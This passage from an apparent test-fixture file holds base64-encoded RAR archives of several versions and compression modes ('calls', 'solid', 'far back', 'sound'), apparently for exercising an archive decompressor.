        "zXmTV356aXFJmcvaoqtDXuTWLXVkAANdK6qdlBYpKJLY5nspTiBlQvRipLVRh4dTof7wHXdWUQMFBAA=",
    "rar 5, calls":
        "UmFyIRoHAQDz4YLrCwEFBwAGAQGAgIAAL4NyZycCAwupCAS6I6SDArOtl+2ABQEJY2FsbHMuZXhlCgMTh/Uva1UX"
        "LxTPtCUEIGVFREMvNgZu6zJHIzJC0MQ1DITNZuszWZsb1mbDNZmwtBgKEgRBgLBUVERERERERUdjsjNXZGb11jNW"
        "KzbCfCfCBPQaT0mkkwUFBQUFBQVFRESUmj6IR9MJIpXKu4uZ3vWd2fGT8bgYHSrvvOcr1dvv52+1V9Kqrq+c8urM"
        "5yvL2ubz8l/gAN0InU6xXR/6Lnf9Vp1K1Fp0gE6vY5OuLzP7Tz/dGTx1QWGWTOl1RGp6y1mHY1ytITUumuapFWxg"
        "oVyto5PznnLO9fZ0zJWi2C1tELmZxoyo1RcRdKU19WmNrPWIqsXF4rBafIzeMzzWrm/aK2h8V/ppNYcVHEXWTzvM"
        "4biPWIqAotEwWtr8SG225qm2D5UW1GFabNNYKmuIuBPPt5n/SfnGjnuW5e56bBbgy5Hzce2aU4mJriqLXXT7vKDo"
        "uU13+bRqehdql2d9I2xBsb0rjiBT3DVBsqSy/EemKFxF1ZPPvrG2HLiKnF705lSNXLm2W5pqRNeB8LB9p6swZCel"
        "4Oyfn1AoIu05diziktrYArnZKRAD2zHzMuGo0Fc9Lj6F+vmJQRfBmj1kGHEot1pUbm2PbNP3Y5D5pMjPS8PIfvha"
        "gi1GlPXX9Ubus0oJxcD2zb8zehej4n0snbc/WY4iqBfFhJrRHX93nKsSbquNFOYZYeE+Mz3CugnnitNRvqqEtV1z"
        "Kka7xyfV31DcmKkMCLqexeiCZCel+nDyg1GGXycNgt2+GV8497lOTGowvVzL1JtZzbmSmvHuX4+B2pdv7DBbuO1l"
        "8XnpNyZJrr+9V/T3DdlqSI9Lk+iKUy+b15GJ8Gk3Ji5CjxZp9GQHpeTVFFF3HCQiF7wgIUKPq6qQAHhfz04pPL6N"
        "ACIZGKBXQo/ZwT6MgPS8v+BSkXdYKEQvsUCNCnlg1ndA+7yi6LWXLzHQ+G7WL69IGJ8bgNyYHzqkjCxuAfRiz0vO"
        "0gpAXe5hCIdl1uV86B221PoyEwrYCluX3fsaHoh7voAQnHcesOjK5jAuBSqXgZcEQ094AsyHcb8+jIzEzfik4vwq"
        "JAH35gESFHubcSkBbDaJSiXha+QiHa8k0MgQo7nXn2T+TdoKVC/HPgiHw5YBRkPdaM+jITGFjik0vExwRDU6OSQF"
        "1lj6mLMTs+KUC/LEBEPjwEESFHvOQfRkRjZ4ApCXjYgIh23WALf+nCu+mTtIwmQdgKTC5G+BEPl3wEJkPHu5IAJm"
        "JaClqXkWwkN1fqAVzId5559gMDJ/6ilMv31r/UQH51gRoa5rg0U7/76cLaqFFF5TuTBDud6BGhjRXu9PtUxJlrCK"
        "Ty5VnvHiepD6c8P8DyMM+zjAzbX4pSLzfzNQnPu7/KeogF9hn2iYTKGeFKxc3m2TUwT+zRIFmQ+Nuz7UMDNvuxSA"
        "ta0WJ98xP9MCof4dd1ZRAwUEAA==",
    "rar 2, solid":
        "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",
    "rar 2, far back":
        "UmFyIRoHAM+QcwAADQAAAAAAAAAomXSAgCcA0QwAALT2BAACh4VEOAAAACEUMwcAIAAAAGZhci5iaW5N4ZVRVQjM"
        "ABFjgF3ZnnnnYwYPEbO596MbM22A2wGwGDMGxlmFhbAsszB5DbM88882lPCSeEk9HFFMUolIpIolEo4o0op4yeES"
        "cUU8H5/ufcpRJtRVrvalVG2o0uex1LvjVc3rdV9vHWvvvvav8Acreu73VUWuL+/X42rV8hyOx7Xrur2O17bZ9V2G"
        "x6zsu52O26nZ7LY8hb1Nn2PW7bdMzW7222nZdxsdl2XW63dzMe83Hm06ntf+y+15+PedjzWjV9s1Me8/J3nMzRt6"
        "mr3tDHmrG77Zm6GTejjzWjl9uzmljzVjs5n335p5O85o3+damP9enf7xmXBtqx6+351vT1u9cG2rHpvNnMy4ONaP"
        "32/P0py4O5q+AaWauDzVuCbw70zWj99vzsPP7g+nrRwgGTNWPzepePuZcH+tcF8AzsABuEGzWTelflXzbhAs1N5l"
        "/gGbcINmXwDQnM24Qpqzmpfj/m3CDZqbz78As2ZPWpeEWboT9Ofh4BcIWTzqYXBkyZfANDAArhDs1k3p29PW71wg"
        "6sfm9G/ALOmT1+jafmdcIU86d9wZ1wg5POhf6BnZM2s9Zt+EedcIWT3fpjzrhB1bgm9G8Yc6ZZl8A/PacuELVuDJ"
        "zMx9rhBs1OX5A864QrMvgGjf+DPuEOzVnM+8Is+4Qp1N514A58yzV8AzMfbOydpzC/7hB1Y/N6l+WPPmWZfb9O8I"
        "c+4Qp1fANK/ALPuEGedLC35MyetLDwG4QsnnDv6Fwg5POFwaGTNrk84eQ6FwhZPOHsOhcIOTzgEWhcIWT1eMWhkz"
        "Vj99vwwh0LhBs1N4YxaEyavgGGSPQuEKzqzmGWPQ1MetW4L7fhmk0bhBmr4Bhnl0bhCs6s5hol0bhBs6m8NM2jMm"
        "r4Bhqn0bhCs6s5hrn0bMs6m8Nij/yud74Bhs06Nwh2dWcw2qdG4QrOpzD2GZZq+AXx/Ssyavt+G7TpZmTvfbsN6r"
        "SuEGavgGG/XpXCFZ1Z2vGLSuEHVuCbw4bNKZNYQC/IJpXCFZ1ZzDjt0rhBs62U/MOS7SmTV8Aw5b9K4QrOrOYc1+"
        "nZlnU3hz4acyavgGEhjp3CHZ1ZzCRx07hC2lnybwt1wg60fs3hJ46cyzV9vwlMdO4QbNTeErlpzJq+AYABZmrH8m"
        "8JfHTuECzU3/8mMZlmXwDCZx1LhB1bgs5hNYalwgWa6yfmE3hqTLM2WKv7btv3DXa/YbjuW57puu7bvvG871ve+b"
        "7v2/8BwPBcHwnC292edur////3cNj94tdk+T68Pj94tzyfJ9eIx+9u3rH/36I59OJx+vzv4PH8yfXYz/3GY/mT68"
        "Vinrb8zH8/YhBinvlMfz9h+79UT9v5/Ge4VjBA3DusZ7h5DXftNd/K13+bX69r+Na/mmw7FsPNbD+FuP+zcagEDc"
        "ebxnuXeNy/cbl/o3PVvCX3Po8Z7n5bdP7G6b83ToW6+g3X/JuvwW7do3b8Tdt5bv1Dd/3W77i3jpm8fvN43tvO0b"
        "z/Q3nj29eM3r/hvXSt7/jb3yDe/Tb5u7fO9b5/u33q2+/jb70Tfv62/c637+lv/PN//tb/0jgPyOA69wH/Lge+xY"
        "y4Hf8Z8D7jguRcF/U4LrXB7g4P1HB8k4T/Bwn2HCcW4X+dwvZtYAJfhv5sZ8N2zhuOcP/e4fxHD8w4j8ziP4HEbZ"
        "xOc4n8rif32x7tseWbHdnFf3OK9lxW1e+5d77gXvv9XF/xOL9JxfbuM6Bxme4zgHv/+nv/8Xv/5HG/tuN9FxvfuO"
        "7hx2zcd074H0XwOcfA5l8HlXweTav74Hwq8PgfC5nGfwsafDrC+B8Osh8D4dZb4HxKznwPiVovgfErUfA4/LNd/H"
        "1snwOPravgfFrcPgfFrdvgfFrfPgfGrgvgfGyziP+N6WM+QrlPgchXNfA5CpA+BmVI3wMypM+BmZZKX5tSx8DNqX"
        "vgZtTJ8DOqavgZ1Th8DO/LjPPyyfPz6oL4GfVEfA0Ko74GhVKfA0Kpr4GjVQfA0csqb9Gqs+BpVWXwNKvUIGlVff"
        "il9OiE+Bp0RXwNPLCQ/UolvgalE58DUoovgcjRUfA5Giu+ByNFp8D4+WF1/x6MD4Hx6Mb4HJUZnwOSo0vgclRsfA"
        "+RRvfA+Rlhyf8ijq+B8mjw+B8mj2+B8mj8+BydIF+3S/J0hHwOT/HjPlKRT4HKUjXwOUpIPgcrSTfA5Wks+BytJl"
        "8DlssTj+WpPvgctSifA5elK+By9Kh8Dl6Vb4HMUrnwOYyxYv5ilo+BzNLd8DmaXT4HM0vXwPlWsA+B8q1g3wPlZW"
        "wz/l2sS+X+Xaxj9fLfLtY98v8y1kny/zLWVfL/M37GXNZWzb+atZ58vzVrQvl+bqAS/N2tO+X5u1qny/OWta/b5b"
        "nMrbB/OV5BL/NtbZ8v821uXy/zbW8fL/Otb98v861wny/zsrcV/z7XIfL/Ptct8v8+1zny/O2ui+X5211Hy/O2uu"
        "+X57K3afz1ruvl+eteB8vz9rxv2Etz9rzPl+ftel8v9C17Hy/0Mre9/0LXyfL/RtfV8vR1dA1Y/L9BXn8v0FA/L9"
        "BQ/y/Q1i/rpboayfy/Q5Zmf6Ks/8Doq0vwOirV/A+lWw/A+lWz/A+lW2/A6PLNz/o63n4HR1v/wOkrhfgdJXF/A6"
        "SuR+B9OuX+B9PLOd/6dSH8Dpa6EDpak/9vl+lqVfgdNUt/A6aph+B01QDYS/T1NvwOnqc/gdPU8/A6ip/+B1FUL8"
        "DqKov4H1MspH/qVS/wPqVTvwPq/ixn9Wqp+B9Wqv+B1NVr8Dqcsrv+pogfgfWoh/gfWojfgfWok/gdVRM/A6qif+"
        "B1WWFL+yoq/gbKix+BsqLf4HV0XvwOrow/gdXRk/A6zLDP/rKNX4HWUbfwOto4fgdbRz/A62jt+B11Hn8DrssPn+"
        "uo//gbOkF+Bs6Qv4GzpEfgdfSL/A6+kd+B1+WJH/YUlPwOwpL/gdhSa/A2lJ38DaUoPwNpSj/r5f6+WKb/16VP4H"
        "16Vn4HY0r/wOxpZfgdjS1/A7Klx+B2VeoQOypffgdnawP4HZ2sJ+B2drD/gbXxMZ7W1jfwNrlbIf7S1k/y/aWst+"
        "X7S1mfy+2tZz8vtrWf/L7a1ovy/a5W0v+13bGXa2tX+X7a1rvy/bWtj+X7a1tPy/b8DjLt8rbr/b2t7+X7i1wPy/"
        "cWuH+X7joMZdza5P5fubXM/L9zlbn/7q10vy/dWur+X7q12Py/d2u3+X7u13vy/d2vD+X7zK3k/3lrz/l+8o6wl+"
        "9te38v3tr4fl+9tfP8v9i19vy+r++X+xXh8v9mvb5f7OWCf9msL4H2qyHwPtVlvgfarOfA+3Wi+B9utR8D7eWa7/"
        "uVsnwPuVtXwPuVuHwPu1u3wPu1vnwPu1wXwO+yziP76uO+B31cp8D71c18D71SB+wl/vVI3wPv1JnwPv5ZKX/fqW"
        "PgfgqXvgfgqZPgfgqavgd/U4fA7+p2+B3+WT5/gVQXwPAqiPgeB+bGfg1SnwPBqmvgeDVQfA8LLKm/wqqz4HhVWX"
        "wPDryCB4dV9+wl/DohPgeJRFfA8TLCQ/xKJb4Hi0TnwPFoovgeLRUfA8aiu+B41Fp8DxssLr/HowPgePRjfA8ejM"
        "+B5FGl8DyKNj4Hkfkxn5PSPJo6vgeTR4fA8qj2+B5VH58DyqQL4Hl0hHwPLyxDv8ukU+B5lI1+ul/MpIPgeZSTfA"
        "82ks+B5tJl8DzcsTj/OpPvgedSifA86lK+B59Kh8Dz6Vb4Hn0rnwPQyxYv9Clo+B6FLd8D0aXT4Ho0vXwPRtYB8D"
        "0t5xn6WVsM/0rWJfL+naxj5f07WPfL+nayT5f1LWVfL+pazD5f1MrZt/q2s8+X9W1oXy/q10Jf1rWnfL+ta1T5f1"
        "rWtfL+vlbYP9fhcZeva2z5f2LW5fL+xa3j5f2LW/fL+za4T5f2crcV/s2uQ+X9q1y3y/tWuc+X9q10Xy/t2uo+X9"
        "u113y/t5W7T/ctd18v7lrwPl/cteN8v7trzPl/dtel8v7tr2Pl/w5W97/w2//vd/gGIAAAAAAAAxAAAAAAAAAAAA"
        "AAAAAAAAAAAAxAADEAAAAAAAAAAAAAAAAAAAAABiAAAAAAAAAAAGIAAAYgAGIBiAAMQAAxAAAAAAAAAAAAAAMQAA"
        "AADEBiAAAAAYgAAAAAYgAAAABiAMQAAAAADEAAYgAAGIAAABiAAAYgYgAAAAxAAAAYgAAAADEAxAAAAAAAxYgAAA"
        "AAAAAAAGLEAAMWJiAAAAAAAADEAGIAAAx/02t9laH/v2b6+9v7SXwY/9H9f5z+/1vnSP97f18HgAGP+JcRD/qEA9"
        "5GPcRDfpkAt5DJcRB/pkAd5AFcRA60avtl5YNZlmrOe9v7s7wDH+wA==",
    "rar 2, sound":
        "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"
